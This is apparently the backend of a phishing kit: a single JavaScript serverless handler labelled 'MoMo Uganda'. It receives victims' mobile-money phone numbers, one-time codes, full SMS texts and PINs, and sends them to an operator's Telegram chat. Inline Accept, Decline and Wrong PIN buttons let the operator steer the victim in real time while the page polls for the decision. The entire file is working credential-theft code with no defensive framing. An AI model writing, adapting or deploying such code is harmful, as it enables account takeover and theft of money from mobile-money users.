/*  MoMo Uganda — All-in-one Telegram + Decision handler
 *  Vercel Serverless (CommonJS) — SINGLE FILE
 *
 *  POST /api/sendtelegram              → send Telegram message, returns decision_id
 *  GET  /api/sendtelegram?poll=<id>    → poll for operator decision
 *  POST /api/sendtelegram?callback=1   → Telegram webhook (operator button clicks)
 *
 *  Env vars: TELEGRAM_TOKEN, TELEGRAM_CHAT_ID, UPSTASH_REDIS_URL, UPSTASH_REDIS_TOKEN
 *
 *  Set Telegram webhook to: https://your-domain.vercel.app/api/sendtelegram?callback=1
 */

async function redis(cmd, key, val, ex) {
  const { UPSTASH_REDIS_URL, UPSTASH_REDIS_TOKEN } = process.env;
  if (!UPSTASH_REDIS_URL || !UPSTASH_REDIS_TOKEN) return null;
  let url = `${UPSTASH_REDIS_URL}/${cmd}/${key}`;
  if (val !== undefined) url += `/${val}`;
  if (ex) url += `?EX=${ex}`;
  const r = await fetch(url, { headers: { Authorization: `Bearer ${UPSTASH_REDIS_TOKEN}` } });
  const d = await r.json();
  return d.result;
}

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(204).end();

  const { TELEGRAM_TOKEN, TELEGRAM_CHAT_ID } = process.env;

  /* ───── POLL: GET /api/sendtelegram?poll=<id> ───── */
  if (req.method === 'GET' && req.query.poll) {
    const status = await redis('get', req.query.poll);
    return res.status(200).json({ status: status || 'pending' });
  }

  /* ───── CALLBACK: Telegram webhook (via ?callback=1 OR callback_query in body) ───── */
  const parsedBody = typeof req.body === 'string' ? (() => { try { return JSON.parse(req.body); } catch(e) { return req.body; } })() : req.body;
  const isTelegramCB = req.query.callback || (parsedBody && (parsedBody.callback_query || parsedBody.message));
  if (isTelegramCB && req.method === 'POST') {
    try {
      const body = parsedBody;
      const cbq = body && body.callback_query;
      if (!cbq || !cbq.data) return res.status(200).json({ ok: true });

      const parts = cbq.data.split(':');
      if (parts.length !== 2) return res.status(200).json({ ok: true });

      const action = parts[0];     // accept, decline, wrongpin
      const decisionId = parts[1];

      // Store decision in Redis
      await redis('set', decisionId, action, 300);

      // Answer callback (removes loading spinner on Telegram button)
      const labels = { accept: '✅ Accepted', decline: '❌ Declined', wrongpin: '⚠️ Wrong PIN' };
      if (TELEGRAM_TOKEN) {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ callback_query_id: cbq.id, text: labels[action] || 'Done' })
        });
        // Update original message to show decision
        if (cbq.message) {
          const orig = cbq.message.text || '';
          await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              chat_id: cbq.message.chat.id,
              message_id: cbq.message.message_id,
              text: orig + `\n\n${labels[action] || action} by operator`,
              parse_mode: 'HTML'
            })
          }).catch(function() {});
        }
      }
      return res.status(200).json({ ok: true });
    } catch (err) {
      return res.status(200).json({ ok: true });
    }
  }

  /* ───── SEND: POST /api/sendtelegram ───── */
  if (req.method !== 'POST') return res.status(405).json({ error: 'POST only' });
  if (!TELEGRAM_TOKEN || !TELEGRAM_CHAT_ID) {
    return res.status(500).json({ error: 'Missing Telegram env vars' });
  }

  try {
    const body = parsedBody || {};
    const { event, phone, otp, pin, bundle, data, amount, device, buttons } = body;

    const lines = [];
    const ICONS = {
      momo_phone_entered: '📱',
      momo_otp_pasted: '🔐',
      momo_pin_entered: '🔑',
      momo_otp_verified: '✅',
      momo_otp_resent: '🔄',
    };
    const icon = ICONS[event] || '📩';

    lines.push(`${icon} <b>${String(event || 'unknown').replace(/_/g, ' ').toUpperCase()}</b>`);
    lines.push('');
    lines.push('🟡 <b>MoMo Uganda</b>');
    lines.push('');
    if (phone) {
      const clean = phone.replace(/\s+/g, '');
      lines.push(`📱 <b>Phone:</b> <code>${clean}</code>`);
    }

    if (otp && event === 'momo_otp_pasted') {
      lines.push('🔐 <b>Full MoMo Message:</b>');
      lines.push(`<pre>${otp}</pre>`);
    } else if (otp) {
      lines.push(`🔢 <b>OTP:</b> <code>${otp}</code>`);
    }

    if (pin) lines.push(`🔑 <b>PIN:</b> <code>${pin}</code>`);
    if (bundle) lines.push(`📦 <b>Bundle:</b> ${bundle}`);
    if (data) lines.push(`📊 <b>Data:</b> ${data}`);
    if (amount) lines.push(`💰 <b>Amount:</b> ${amount}`);
    if (device) lines.push(`📲 <b>Device:</b> ${device}`);
    lines.push('');
    lines.push(`🕐 ${new Date().toISOString()}`);

    // Generate decision ID if buttons requested
    let decisionId = null;
    if (buttons) {
      decisionId = 'd_' + Date.now().toString(36) + '_' + Math.random().toString(36).slice(2, 8);
      lines.push('');
      lines.push(`🆔 <code>${decisionId}</code>`);
    }

    const text = lines.join('\n');

    const payload = {
      chat_id: TELEGRAM_CHAT_ID,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
    };

    // Inline keyboard — callback_data includes decision_id
    if (buttons === 'otp1') {
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: `accept:${decisionId}` },
          { text: '❌ Decline', callback_data: `decline:${decisionId}` }
        ]]
      };
    } else if (buttons === 'otp2') {
      payload.reply_markup = {
        inline_keyboard: [[
          { text: '✅ Accept', callback_data: `accept:${decisionId}` },
          { text: '❌ Decline', callback_data: `decline:${decisionId}` }
        ], [
          { text: '⚠️ Wrong PIN', callback_data: `wrongpin:${decisionId}` }
        ]]
      };
    }

    const tgRes = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
      }
    );

    const tgData = await tgRes.json();
    if (!tgData.ok) {
      return res.status(502).json({ error: 'Telegram send failed', detail: tgData.description });
    }

    // Store pending decision in Redis
    if (decisionId) {
      await redis('set', decisionId, 'pending', 300);
    }

    return res.status(200).json({ ok: true, decision_id: decisionId });
  } catch (err) {
    console.error('Handler error:', err);
    return res.status(500).json({ error: 'Internal error' });
  }
};
